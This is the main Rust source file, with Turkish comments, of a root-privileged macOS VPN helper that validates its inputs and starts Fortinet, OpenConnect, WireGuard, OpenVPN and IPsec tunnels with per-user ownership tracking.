//! multigate-helper: MultiGate VPN'in root yetkisiyle çalışan küçük yardımcısı.
//!
//! /etc/sudoers.d/multigate-vpn kuralıyla parolasız çalıştırılır. Bu yüzden
//! aldığı her girdiyi sıkı biçimde denetler ve tünel motorlarına yalnızca
//! kendi kurduğu, bilinen seçenekleri verir.
//!
//!   multigate-helper version
//!   multigate-helper status
//!   multigate-helper connect    <id> --host H --port P --user U [--cert SHA256]... [--realm R] [--otp KOD]
//!        Fortinet SSL VPN (openfortivpn). Parola stdin'in ilk satırından.
//!   multigate-helper oc-connect <id> --server S --protocol P --user U [--pin PIN]... [--authgroup G]
//!        OpenConnect. stdin: parola, isteğe bağlı ikinci satır doğrulama kodu.
//!   multigate-helper wg-up      <id>
//!        WireGuard (wg-quick). stdin: yapılandırma dosyasının tamamı.
//!   multigate-helper ovpn-up    <id> [--user U]
//!        OpenVPN. stdin: parola satırı (kullanıcı yoksa boş), yapılandırmanın bayt
//!        sayısı, sonra yapılandırma (izin listesinden geçer, bkz. ovpn.rs).
//!   multigate-helper ipsec-up   <id> --server S --user U [--ike 1|2] [--dh N] [--pfs on|off]
//!                                 [--mode aggressive|main] [--localid L] [--localid-type fqdn|keyid|email]
//!                                 [--peer-id address|any] [--ciphers standard|wide|legacy] [--dh2 N] [--lan-overlap on|off]
//!   multigate-helper ipsec-up   <id> --server S [--ike 1|2] --auth psk [--dh N] [--pfs on|off] [--localid L]
//!   multigate-helper ipsec-up   <id> --server ALAN_ADI --ike 2 --auth cert --user U [--dh N] [--pfs on|off]
//!        Fortinet IPsec (strongSwan). stdin: XAuth/EAP parolası (yalnız PSK'da boş satır), sonra PSK
//!        (sertifika kipinde boş satır: ağ geçidi Let's Encrypt sertifikasıyla doğrulanır).
//!   multigate-helper disconnect <id>
//!
//! Bekçi: connect, oc-connect, ovpn-up, wg-up ve ipsec-up, tünel açık kaldıkça çalışmayı sürdürür
//! ve stdin'i izler. Uygulama hangi yolla kapanırsa kapansın (Çık, çökme,
//! kill, oturum kapatma) stdin kapanır ve yardımcı tüneli indirir.

use std::fs::{self, OpenOptions};
use std::io::{self, BufRead, Read, Write};
use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
use std::os::unix::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, ExitCode, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};

/// Çıktı yazar, hatayı yok sayar. Uygulama kapanınca boru kapanır; Rust'ın
/// println! makrosu kapalı boruya yazarken panikler ve yardımcı, tüneli
/// indiremeden ölür. Bu yüzden yardımcıda println!/eprintln! kullanılmaz.
macro_rules! say {
    ($($t:tt)*) => {{
        let mut out = std::io::stdout().lock();
        let _ = writeln!(out, $($t)*);
        let _ = out.flush();
    }};
}

macro_rules! say_err {
    ($($t:tt)*) => {{
        let _ = writeln!(std::io::stderr(), $($t)*);
    }};
}

mod daemon;
mod dns;
mod ipsec;
mod ovpn;
mod peers;

const VERSION: &str = env!("CARGO_PKG_VERSION");
const RUN_DIR: &str = "/var/run/multigate-vpn";
const BIN_DIRS: [&str; 2] = ["/opt/homebrew/bin", "/usr/local/bin"];
/// Homebrew openvpn'i sbin altına kurar (bağlantısı yoksa formül dizininde).
const OVPN_DIRS: [&str; 4] = [
    "/opt/homebrew/sbin",
    "/usr/local/sbin",
    "/opt/homebrew/opt/openvpn/sbin",
    "/usr/local/opt/openvpn/sbin",
];
/// wg-quick, wg ve wireguard-go'yu bulabilsin; sudo PATH'i sıfırlar.
const SAFE_PATH: &str = "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin";
const OC_PROTOCOLS: [&str; 7] = ["anyconnect", "gp", "pulse", "nc", "f5", "fortinet", "array"];
const TUNNEL_PROCS: [&str; 3] = ["openfortivpn", "openconnect", "openvpn"];

fn main() -> ExitCode {
    let args: Vec<String> = std::env::args().skip(1).collect();
    if args.first().map(String::as_str) == Some("daemon") {
        return match daemon::run() {
            Ok(code) => ExitCode::from(code),
            Err(_) => ExitCode::from(2),
        };
    }
    let (euid, uid) = unsafe { (libc::geteuid(), libc::getuid()) };
    set_caller(sudo_caller(
        euid,
        uid,
        std::env::var("SUDO_UID").ok().as_deref(),
    ));
    ExitCode::from(dispatch(&args))
}

/// Komut dağıtıcısı: sudo ile doğrudan çalıştırılınca da, servisin
/// çatalladığı çocukta da (stdin/stdout/stderr uygulamanın boruları) aynı.
fn dispatch(args: &[String]) -> u8 {
    let rest = args.get(1..).unwrap_or(&[]);
    let result = match args.first().map(String::as_str) {
        Some("version") => {
            say!("{VERSION}");
            Ok(0)
        }
        Some("status") => status(),
        Some("connect") => with_input_deadline(|| connect_fortinet(rest)),
        Some("oc-connect") => with_input_deadline(|| connect_openconnect(rest)),
        Some("wg-up") => with_input_deadline(|| wg_up(rest)),
        Some("ovpn-up") => with_input_deadline(|| ovpn_up(rest)),
        Some("ipsec-up") => with_input_deadline(|| ipsec::up(rest)),
        Some("disconnect") => disconnect(rest),
        _ => Err(
            "kullanım: multigate-helper version|status|connect|oc-connect|ovpn-up|wg-up|ipsec-up|disconnect|daemon"
                .into(),
        ),
    };
    match result {
        Ok(code) => code,
        Err(e) => {
            // Hata metni charon'dan (karşı taraftan) gelebilir: tek satır kalsın.
            say_err!("MULTIGATE-ERROR: {}", e.replace(['\r', '\n'], " "));
            2
        }
    }
}

type R<T> = Result<T, String>;

/// Girdi 15 saniye içinde gelmezse süreç SIGALRM ile sonlanır (stdin'i açık
/// bırakıp hiç yazmayan bir çağıran root süreci sonsuza dek bekletemesin).
/// Her komut girdisini okuyunca `input_done()` ile süreyi kaldırır.
fn with_input_deadline(f: impl FnOnce() -> R<u8>) -> R<u8> {
    unsafe { libc::alarm(15) };
    f()
}

fn input_done() {
    unsafe { libc::alarm(0) };
}

// ---------- denetimler ----------

fn valid_id(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 48
        && s.bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
}

fn valid_host(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 253
        && !s.starts_with('-')
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-' || b == b':')
}

/// OpenConnect sunucusu: ana makine, isteğe bağlı port ve yol, ya da https:// adresi.
fn valid_server(s: &str) -> bool {
    let body = s.strip_prefix("https://").unwrap_or(s);
    !body.is_empty()
        && s.len() <= 300
        && !body.starts_with(['-', '/'])
        && body
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b".-:/_~%".contains(&b))
}

fn valid_cert(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

/// OpenConnect sertifika parmak izi: pin-sha256:<base64>, sha256:<hex> ya da sha1:<hex>.
fn valid_pin(s: &str) -> bool {
    if let Some(b) = s.strip_prefix("pin-sha256:") {
        return (43..=44).contains(&b.len())
            && b.bytes()
                .all(|c| c.is_ascii_alphanumeric() || b"+/=".contains(&c));
    }
    let hex = |h: &str, n: usize| h.len() == n && h.bytes().all(|c| c.is_ascii_hexdigit());
    s.strip_prefix("sha256:").is_some_and(|h| hex(h, 64))
        || s.strip_prefix("sha1:").is_some_and(|h| hex(h, 40))
}

fn valid_realm(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._-".contains(&b))
}

fn valid_group(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && s.trim() == s
        && !s.starts_with('-')
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._- ".contains(&b))
}

fn valid_otp(s: &str) -> bool {
    !s.is_empty() && s.len() <= 16 && s.bytes().all(|b| b.is_ascii_digit())
}

/// Serbest metin (kullanıcı adı, parola): satır sonu ve denetim karakteri
/// olmamalı, başta/sonda boşluk olmamalı.
fn valid_value(s: &str, max: usize) -> bool {
    !s.is_empty() && s.len() <= max && !s.chars().any(|c| c.is_control()) && s.trim() == s
}

/// WireGuard yapılandırmasını süzer. wg-quick'in kabuk komutu çalıştıran
/// anahtarları (PreUp, PostUp, PreDown, PostDown) ve SaveConfig reddedilir;
/// yalnızca bilinen anahtarlar geçer. Yorumlar atılır.
pub fn sanitize_wg(conf: &str) -> R<String> {
    const INTERFACE: [&str; 6] = ["privatekey", "address", "dns", "mtu", "listenport", "table"];
    const PEER: [&str; 5] = [
        "publickey",
        "presharedkey",
        "allowedips",
        "endpoint",
        "persistentkeepalive",
    ];
    if conf.len() > 16 * 1024 {
        return Err("WireGuard yapılandırması çok büyük".into());
    }
    let mut out = String::new();
    let mut section = "";
    let (mut has_iface, mut has_peer, mut has_key) = (false, false, false);
    for raw in conf.lines() {
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        if line.chars().any(|c| c.is_control()) {
            return Err("yapılandırmada geçersiz karakter var".into());
        }
        if line.starts_with('[') {
            section = match line.to_ascii_lowercase().as_str() {
                "[interface]" if !has_iface => {
                    has_iface = true;
                    "interface"
                }
                "[peer]" if has_iface => {
                    has_peer = true;
                    "peer"
                }
                _ => return Err(format!("beklenmeyen bölüm: {line}")),
            };
            out.push_str(if section == "interface" {
                "[Interface]\n"
            } else {
                "\n[Peer]\n"
            });
            continue;
        }
        let (k, v) = line
            .split_once('=')
            .ok_or_else(|| format!("anlaşılmayan satır: {line}"))?;
        let (k, v) = (k.trim(), v.trim());
        let key = k.to_ascii_lowercase();
        let allowed = match section {
            "interface" => INTERFACE.contains(&key.as_str()),
            "peer" => PEER.contains(&key.as_str()),
            _ => false,
        };
        if !allowed {
            return Err(format!("izin verilmeyen anahtar: {k} (PreUp/PostUp gibi komut çalıştıran anahtarlar kabul edilmez)"));
        }
        // Her anahtar kendi dar biçimiyle denetlenir. wg-quick bazı değerleri
        // tırnaksız genişlettiği için joker (glob) karakterleri asla geçmemeli.
        if !wg_value_ok(&key, v) {
            return Err(format!("geçersiz değer: {k} = {v}"));
        }
        if key == "privatekey" {
            has_key = true;
        }
        out.push_str(&format!("{k} = {v}\n"));
    }
    if !has_iface || !has_peer || !has_key {
        return Err(
            "yapılandırmada [Interface] (PrivateKey ile) ve en az bir [Peer] olmalı".into(),
        );
    }
    Ok(out)
}

fn is_b64_key(v: &str) -> bool {
    v.len() == 44
        && v.ends_with('=')
        && v[..43]
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/')
}

fn is_ip(s: &str) -> bool {
    s.parse::<std::net::IpAddr>().is_ok()
}

fn is_cidr(s: &str) -> bool {
    match s.split_once('/') {
        Some((a, p)) => match (a.parse::<std::net::IpAddr>(), p.parse::<u8>()) {
            (Ok(ip), Ok(n)) => n <= if ip.is_ipv4() { 32 } else { 128 },
            _ => false,
        },
        None => is_ip(s),
    }
}

fn is_hostname(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 253
        && !s.starts_with(['-', '.'])
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')
}

fn is_list(v: &str, f: fn(&str) -> bool) -> bool {
    v.split(',').map(str::trim).all(|x| !x.is_empty() && f(x))
}

fn is_endpoint(v: &str) -> bool {
    let (host, port) = if let Some(rest) = v.strip_prefix('[') {
        match rest.split_once("]:") {
            Some((h, p)) => (h, p),
            None => return false,
        }
    } else {
        match v.rsplit_once(':') {
            Some((h, p)) => (h, p),
            None => return false,
        }
    };
    let host_ok = if v.starts_with('[') {
        host.parse::<std::net::Ipv6Addr>().is_ok()
    } else {
        is_hostname(host)
    };
    host_ok && port.parse::<u16>().is_ok_and(|p| p > 0)
}

/// WireGuard anahtarının değeri, o anahtarın beklenen biçiminde mi?
pub fn wg_value_ok(key: &str, v: &str) -> bool {
    match key {
        "privatekey" | "publickey" | "presharedkey" => is_b64_key(v),
        "address" | "allowedips" => is_list(v, is_cidr),
        "dns" => is_list(v, |x| is_ip(x) || is_hostname(x)),
        "mtu" | "listenport" => v.parse::<u16>().is_ok(),
        "persistentkeepalive" => v == "off" || v.parse::<u16>().is_ok(),
        "table" => matches!(v, "auto" | "main" | "off"),
        "endpoint" => is_endpoint(v),
        _ => false,
    }
}

/// `lock_id` kilidi hemen alamazsa bu kadar kez, aralarında bu kadar
/// bekleyerek yeniden dener (toplam ≈200 ms). `id_busy` yoklaması
/// (`status`, öbür yardımcıların sahiplik denetimleri) kilidi bir anlığına
/// tutar; ona denk gelen bir bağlantı "işlem sürüyor" diye reddedilmesin.
const LOCK_TRIES: u32 = 5;
const LOCK_RETRY: Duration = Duration::from_millis(50);

/// Aynı profil için aynı anda iki işlem yürümesin. Dönen dosya açık
/// kaldıkça kilit tutulur.
fn lock_id(id: &str) -> R<fs::File> {
    let f = OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(false)
        .mode(0o600)
        .open(Path::new(RUN_DIR).join(format!("{id}.lock")))
        .map_err(|e| format!("kilit dosyası açılamadı: {e}"))?;
    if flock_retry(&f, LOCK_TRIES, LOCK_RETRY) {
        Ok(f)
    } else {
        Err("bu profil için başka bir bağlantı işlemi sürüyor".into())
    }
}

/// Özel kilidi `tries` kez, aralarında `wait` bekleyerek dener.
fn flock_retry(f: &fs::File, tries: u32, wait: Duration) -> bool {
    use std::os::fd::AsRawFd;
    for i in 0..tries {
        if unsafe { libc::flock(f.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) } == 0 {
            return true;
        }
        if i + 1 < tries {
            thread::sleep(wait);
        }
    }
    false
}

/// Profilin kilidini şu an başka bir yardımcı tutuyor mu?
fn id_busy(id: &str) -> bool {
    use std::os::fd::AsRawFd;
    let Ok(f) = OpenOptions::new()
        .write(true)
        .open(Path::new(RUN_DIR).join(format!("{id}.lock")))
    else {
        return false;
    };
    unsafe { libc::flock(f.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) != 0 }
}

/// Motorları temiz bir ortamla ve kök dizinden çalıştır.
fn clean(cmd: &mut Command) -> &mut Command {
    cmd.env_clear().env("PATH", SAFE_PATH).current_dir("/")
}

/// wg-quick arayüz etiketi: dosya adından türetilir, en fazla 15 karakter.
pub fn wg_name(id: &str) -> String {
    let mut h: u32 = 0x811c9dc5;
    for b in id.bytes() {
        h ^= b as u32;
        h = h.wrapping_mul(0x01000193);
    }
    format!("mg{h:08x}")
}

// ---------- yardımcılar ----------

fn find_bin(name: &str) -> R<PathBuf> {
    find_in(&BIN_DIRS, name)
}

fn find_in(dirs: &[&str], name: &str) -> R<PathBuf> {
    dirs.iter()
        .map(|d| Path::new(d).join(name))
        .find(|p| p.is_file())
        .ok_or_else(|| format!("{name} bulunamadı (Homebrew ile kur)"))
}

/// 0.7.x'in sudo ile kurulan yardımcısı ve sudoers kuralı.
#[cfg_attr(feature = "devtest", allow(dead_code))]
const LEGACY_HELPER: &str = "/usr/local/libexec/multigate-helper";
#[cfg_attr(feature = "devtest", allow(dead_code))]
const LEGACY_SUDOERS: &str = "/etc/sudoers.d/multigate-vpn";

/// Uygulamanın 0.7.x'te yazdığı sudoers kuralının birebir biçimi mi?
/// `<kullanıcı> ALL=(root) NOPASSWD: /usr/local/libexec/multigate-helper`
#[cfg_attr(feature = "devtest", allow(dead_code))]
fn is_our_sudoers(text: &str) -> bool {
    let Some(line) = text.strip_suffix('\n') else {
        return false;
    };
    let Some(user) = line.strip_suffix(&format!(" ALL=(root) NOPASSWD: {LEGACY_HELPER}")) else {
        return false;
    };
    !user.is_empty()
        && user.len() <= 64
        && user
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-' || b == b'.')
}

/// Root'a ait, bağlantı olmayan düzenli bir dosya mı? (lstat)
#[cfg_attr(feature = "devtest", allow(dead_code))]
fn root_regular_file(path: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    fs::symlink_metadata(path).is_ok_and(|m| m.file_type().is_file() && m.uid() == 0)
}

/// Servis ilk kez çalışınca sudo ile kurulmuş eski yardımcıyı kaldırır.
/// sudoers dosyası yalnız uygulamanın yazdığı biçimle birebir aynıysa,
/// yardımcı yalnız root'a ait düzenli bir dosyaysa silinir.
#[cfg_attr(feature = "devtest", allow(dead_code))]
pub(crate) fn migrate_legacy(log: fn(&str)) {
    if root_regular_file(LEGACY_SUDOERS) {
        match fs::read_to_string(LEGACY_SUDOERS) {
            Ok(t) if is_our_sudoers(&t) => match fs::remove_file(LEGACY_SUDOERS) {
                Ok(()) => log("eski sudoers kuralı kaldırıldı"),
                Err(e) => log(&format!("eski sudoers kuralı kaldırılamadı: {e}")),
            },
            _ => log("eski sudoers dosyası beklenen biçimde değil, dokunulmadı"),
        }
    }
    // Dizin de root'un olmalı ve bağlantı olmamalı: kullanıcıya ait bir
    // /usr/local/libexec (Intel Homebrew) başka bir yere yönlendirilebilirdi.
    let dir_ok = {
        use std::os::unix::fs::MetadataExt;
        fs::symlink_metadata("/usr/local/libexec").is_ok_and(|m| m.is_dir() && m.uid() == 0)
    };
    if dir_ok && root_regular_file(LEGACY_HELPER) && !Path::new(LEGACY_SUDOERS).exists() {
        match fs::remove_file(LEGACY_HELPER) {
            Ok(()) => log("eski yardımcı kaldırıldı"),
            Err(e) => log(&format!("eski yardımcı kaldırılamadı: {e}")),
        }
    }
}

fn run_dir() -> R<PathBuf> {
    let dir = PathBuf::from(RUN_DIR);
    fs::create_dir_all(&dir).map_err(|e| format!("{RUN_DIR} oluşturulamadı: {e}"))?;
    fs::set_permissions(&dir, fs::Permissions::from_mode(0o700)).map_err(|e| e.to_string())?;
    Ok(dir)
}

fn pid_file(id: &str) -> PathBuf {
    Path::new(RUN_DIR).join(format!("{id}.pid"))
}

fn wg_conf(id: &str) -> PathBuf {
    Path::new(RUN_DIR).join(format!("{}.conf", wg_name(id)))
}

fn alive(pid: i32) -> bool {
    pid > 1 && unsafe { libc::kill(pid, 0) } == 0
}

/// pid gerçekten bizim başlattığımız türden bir tünel süreci mi? (Eski pid
/// dosyası başka bir sürece denk gelirse onu öldürmemek için.)
fn is_tunnel(pid: i32) -> bool {
    if !alive(pid) {
        return false;
    }
    Command::new("/bin/ps")
        .args(["-p", &pid.to_string(), "-o", "comm="])
        .output()
        .map(|o| {
            let comm = String::from_utf8_lossy(&o.stdout).trim().to_string();
            TUNNEL_PROCS.iter().any(|t| comm.ends_with(t))
        })
        .unwrap_or(false)
}

fn read_pid(id: &str) -> Option<i32> {
    fs::read_to_string(pid_file(id)).ok()?.trim().parse().ok()
}

/// Etiketin (`wg_name`) WireGuard arayüzü açıksa gerçek adı (utunN);
/// hangi profilin açtığına bakmaz (bkz. `wg_iface`).
fn wg_label_iface(id: &str) -> Option<String> {
    let name = fs::read_to_string(format!("/var/run/wireguard/{}.name", wg_name(id))).ok()?;
    let iface = name.trim().to_string();
    let sock = format!("/var/run/wireguard/{iface}.sock");
    (iface.starts_with("utun") && Path::new(&sock).exists()).then_some(iface)
}

/// Bu profilin WireGuard tüneli açıksa arayüzü (utunN). Etiket bir
/// özetten türediği için başka bir profille çakışabilir: işaret (`.wgid`)
/// bu kimliği taşımıyorsa arayüz ve yapılandırma bu profilin sayılmaz.
fn wg_iface(id: &str) -> Option<String> {
    if !wg_owned(id) {
        return None;
    }
    wg_label_iface(id)
}

fn wg_marker_path(id: &str) -> PathBuf {
    Path::new(RUN_DIR).join(wg_marker_name(id))
}

/// İşaretteki kimlik (en çok 256 bayt okunur).
fn read_wg_marker(id: &str) -> Option<String> {
    let mut text = String::new();
    fs::File::open(wg_marker_path(id))
        .and_then(|f| f.take(256).read_to_string(&mut text))
        .ok()?;
    Some(text)
}

/// Etiketin işareti bu profili mi gösteriyor?
fn wg_owned(id: &str) -> bool {
    wg_marker_matches(read_wg_marker(id).as_deref(), id)
}

/// Etiket başka bir profilde mi? Etiketin arayüzü ya da yapılandırması
/// duruyor ve işaret bu kimliği taşımıyor (başka kimlik ya da işaret yok).
/// Arayüzü ve yapılandırması kalmamış eski bir işaret etiketi tutmaz.
fn wg_label_taken(marker: Option<&str>, id: &str, iface_or_conf: bool) -> bool {
    iface_or_conf && !wg_marker_matches(marker, id)
}

fn ensure_not_running(id: &str) -> R<()> {
    if read_pid(id).is_some_and(is_tunnel) || wg_iface(id).is_some() {
        if foreign(caller(), read_owner(id)) {
            return Err(FOREIGN.into());
        }
        return Err("bu profil zaten bağlı".into());
    }
    Ok(())
}

// ---------- kullanıcı kapsamı ----------
//
// Her tünelin yanında, onu açan kullanıcının uid'si `<id>.owner` dosyasında
// durur (root'a ait 0700 dizinde, 0600). `status` yalnız çağıranın
// tünellerini gösterir; başka bir kullanıcının tüneli aynı profil kimliğiyle
// açılamaz ve kesilemez. Kapsam bir güvenlik sınırı değildir (çağıranlar
// zaten yöneticidir); bir kullanıcının, diğerinin tünelini yanlışlıkla
// görmesini ya da kesmesini önler.

const FOREIGN: &str = "Bu profil adıyla başka bir kullanıcının tüneli açık";

/// Çağıranın uid'si; süreç başında bir kez ayarlanır. `None`: kapsam yok
/// (root doğrudan çalıştırdı), her şey görünür.
static CALLER: std::sync::OnceLock<Option<u32>> = std::sync::OnceLock::new();

/// Yalnız `main` (sudo yolu) ya da servisin çocuğu (`daemon::serve`)
/// çağırır; ikinci çağrı yok sayılır, değer sonradan değiştirilemez.
fn set_caller(uid: Option<u32>) {
    let _ = CALLER.set(scope(uid));
}

/// root (uid 0) kapsamsızdır: her tüneli görür.
fn scope(uid: Option<u32>) -> Option<u32> {
    uid.filter(|&u| u != 0)
}

fn caller() -> Option<u32> {
    CALLER.get().copied().flatten()
}

/// sudo yolunda çağıran: `SUDO_UID`'yi sudo kendisi koyar (kullanıcının
/// verdiği değerin üzerine yazar); onu değiştirebilen biri zaten root'tur.
/// Süreç root değilse gerçek uid kullanılır.
fn sudo_caller(euid: u32, uid: u32, sudo_uid: Option<&str>) -> Option<u32> {
    if euid != 0 {
        return Some(uid);
    }
    sudo_uid.and_then(parse_uid)
}

fn parse_uid(s: &str) -> Option<u32> {
    let s = s.trim();
    (!s.is_empty() && s.len() <= 10 && s.bytes().all(|b| b.is_ascii_digit()))
        .then(|| s.parse().ok())
        .flatten()
}

fn owner_file(id: &str) -> PathBuf {
    Path::new(RUN_DIR).join(format!("{id}.owner"))
}

/// Tünelin kayıtlı sahibi. Kayıt yoksa ya da bozuksa `None` (sahipsiz:
/// kapsamdan önce açılmış ya da root'un açtığı tünel, herkese görünür).
fn read_owner(id: &str) -> Option<u32> {
    let mut s = String::new();
    fs::File::open(owner_file(id))
        .ok()?
        .take(16)
        .read_to_string(&mut s)
        .ok()?;
    parse_uid(&s)
}

/// Kayıtlı sahip, çağırandan başka bir kullanıcı mı? Kapsamsız çağıran
/// (root) ya da sahipsiz tünel için hayır.
fn foreign(caller: Option<u32>, owner: Option<u32>) -> bool {
    matches!((caller, owner), (Some(c), Some(o)) if c != o)
}

/// `status` satırının ilk sözcüğü profil kimliğidir ("<id> pid N",
/// "<id> wg utunN", "<id> ipsec utunN|-").
fn line_visible(line: &str, caller: Option<u32>, owner: impl Fn(&str) -> Option<u32>) -> bool {
    match line.split_whitespace().next() {
        Some(id) => !foreign(caller, owner(id)),
        None => true,
    }
}

/// Profilin tüneli açık ya da açılmakta mı? (Kilidi bir bekçi tutuyor,
/// motor süreci yaşıyor, WireGuard arayüzü duruyor ya da charon'da bu
/// kimlikle yüklü bir IPsec bağlantısı var; bekçisi ölmüş, sahipsiz kalan
/// bağlantı da sayılır.) `claim`, `disconnect` ve `status`taki sahiplik
/// temizliği aynı tanımı kullanır. charon'a yalnız vici soketi varsa
/// sorulur (bkz. `ipsec::loaded`); charon başlatılmaz. charon yanıt
/// vermezse sonuç "bilinmiyor"dur.
fn tunnel_state(id: &str) -> ipsec::Loaded {
    tunnel_state_with(id, || ipsec::loaded(id))
}

/// `tunnel_state`, charon'un cevabı verilen işlevden (`status`, tek bir
/// `ipsec::Conns` görüntüsünü bütün kayıtlara uygular).
fn tunnel_state_with(id: &str, ipsec: impl FnOnce() -> ipsec::Loaded) -> ipsec::Loaded {
    live_verdict(
        id_busy(id) || read_pid(id).is_some_and(is_tunnel) || wg_iface(id).is_some(),
        ipsec,
    )
}

/// Yerel kanıt (kilit, süreç, arayüz) yeterlidir; yoksa charon'a sorulur.
fn live_verdict(local: bool, ipsec: impl FnOnce() -> ipsec::Loaded) -> ipsec::Loaded {
    if local {
        ipsec::Loaded::Yes
    } else {
        ipsec()
    }
}

/// Sahiplik kararlarında güvenli taraf: durumu bilinmeyen tünel açık
/// sayılır. Başka kullanıcının kaydı varken charon yanıt vermiyorsa o
/// profil adıyla bağlanılmaz ve kesilmez; `status` kaydı silmez (yalnız
/// kesin "yok"ta silinir).
fn maybe_live(s: ipsec::Loaded) -> bool {
    s != ipsec::Loaded::No
}

/// Tünel boyunca sahiplik kaydı; düşünce (tünel bitince) silinir.
struct OwnerMark(PathBuf);
impl Drop for OwnerMark {
    fn drop(&mut self) {
        let _ = fs::remove_file(&self.0);
    }
}

/// Bağlanmadan önce: başka kullanıcının açık tüneline dokunma, kilidi al,
/// profilin açık olmadığını doğrula, sahipliği kaydet. Dönen değerler tünel
/// boyunca tutulur (OwnerMark kilitten önce düşer).
fn claim(id: &str) -> R<(fs::File, OwnerMark)> {
    let lock = claim_lock(id)?;
    Ok((lock, mark_owner(id)?))
}

/// `claim`ın ilk yarısı: sahiplik denetimi, kilit ve "zaten açık mı"
/// denetimi. Kayıt yazılmaz; IPsec, motor denetimlerinden (SA zaten ayakta
/// mı) sonra `mark_owner` çağırır: başarısız ikinci bir bağlantı canlı
/// tünelin kaydını silmesin.
fn claim_lock(id: &str) -> R<fs::File> {
    if foreign(caller(), read_owner(id)) && maybe_live(tunnel_state(id)) {
        return Err(FOREIGN.into());
    }
    let lock = lock_id(id)?;
    ensure_not_running(id)?;
    Ok(lock)
}

/// Sahiplik kaydını yazar. Önceki (bitmiş) tünelden kalan kayıt yerine
/// yenisi; kapsamsız çağıranda kayıt yazılmaz, tünel sahipsiz olur.
/// Dönen değer, kilitten sonra tanımlanmalı (önce düşsün).
fn mark_owner(id: &str) -> R<OwnerMark> {
    let path = owner_file(id);
    let _ = fs::remove_file(&path);
    if let Some(uid) = caller() {
        write_private(&path, &format!("{uid}\n"))?;
    }
    Ok(OwnerMark(path))
}

/// Tek satır okur; en fazla 1 KiB (satır sonu gelmeyen dev girdiyle root
/// sürecin belleği şişirilemesin).
fn read_line(stdin: &mut impl BufRead) -> R<String> {
    let mut s = String::new();
    stdin
        .take(1024)
        .read_line(&mut s)
        .map_err(|e| e.to_string())?;
    Ok(s.trim_end_matches(['\r', '\n']).to_string())
}

/// Motorun çıktısını yardımcı üzerinden iletir. Motor uygulamanın borusuna
/// doğrudan yazmaz; uygulama kapanınca SIGPIPE ile temizliği yarıda kalmaz.
/// Okuma yalnızca EOF'ta biter: geçersiz UTF-8 ya da aşırı uzun bir satır
/// iletimi kesmez (kesseydi motor yine kapalı boruya yazıp ölürdü).
/// Dönen sayaç, biten okuyucu sayısıdır.
/// Motorun satırı uygulamaya iletilirken yardımcının işaretlerini taklit
/// edemesin: "MULTIGATE-" ile başlayan motor satırları öneklenir. Böylece
/// satır başındaki bir `MULTIGATE-…` yalnızca yardımcının kendisinden gelir.
fn engine_line(line: &str) -> std::borrow::Cow<'_, str> {
    if line.trim_start().starts_with("MULTIGATE-") {
        format!("motor: {line}").into()
    } else {
        line.into()
    }
}

/// Motorun her çıktı satırı için çağrılan isteğe bağlı kanca.
type LineHook = Arc<dyn Fn(&str) + Send + Sync>;

fn relay(child: &mut Child, hook: Option<LineHook>) -> Arc<std::sync::atomic::AtomicUsize> {
    fn pump(
        mut r: impl io::Read + Send + 'static,
        done: Arc<std::sync::atomic::AtomicUsize>,
        hook: Option<LineHook>,
    ) {
        thread::spawn(move || {
            let mut reader = io::BufReader::new(&mut r);
            let mut buf = Vec::new();
            loop {
                buf.clear();
                match (&mut reader).take(64 * 1024).read_until(b'\n', &mut buf) {
                    Ok(0) => break,
                    Ok(_) => {
                        let line = String::from_utf8_lossy(&buf);
                        let line = line.trim_end_matches(['\r', '\n']);
                        // Kanca satırdan önce çalışır: uygulama "tünel açıldı"yı
                        // gördüğünde rotalar düzeltilmiş ve arayüz bildirilmiş olur.
                        if let Some(h) = &hook {
                            h(line);
                        }
                        say!("{}", engine_line(line));
                    }
                    Err(e) if e.kind() == io::ErrorKind::Interrupted => continue,
                    Err(_) => break,
                }
            }
            done.fetch_add(1, Ordering::SeqCst);
        });
    }
    let done = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    match child.stdout.take() {
        Some(out) => pump(out, done.clone(), hook.clone()),
        None => {
            done.fetch_add(1, Ordering::SeqCst);
        }
    }
    match child.stderr.take() {
        Some(err) => pump(err, done.clone(), hook),
        None => {
            done.fetch_add(1, Ordering::SeqCst);
        }
    }
    done
}

/// stdin kapanınca (uygulama kapandı) `true` olan bayrak.
fn watch_stdin() -> Arc<AtomicBool> {
    let closed = Arc::new(AtomicBool::new(false));
    let flag = closed.clone();
    thread::spawn(move || {
        let _ = io::copy(&mut io::stdin().lock(), &mut io::sink());
        flag.store(true, Ordering::SeqCst);
    });
    closed
}

/// SIGTERM/SIGHUP/SIGINT gelince yardımcı ölmesin: işleyici yalnız bayrak
/// koyar, bekçi döngüsü bayrağı stdin'in kapanması gibi görüp tüneli indirir.
/// Motorlar ayrı süreç grubunda olabilir (openvpn); yardımcı sessizce ölseydi
/// tünel yetim kalırdı.
static SIGNALLED: AtomicBool = AtomicBool::new(false);

extern "C" fn on_signal(_: libc::c_int) {
    // Sinyal işleyicisinde yalnız atomik yazma (async-signal-safe).
    SIGNALLED.store(true, Ordering::SeqCst);
}

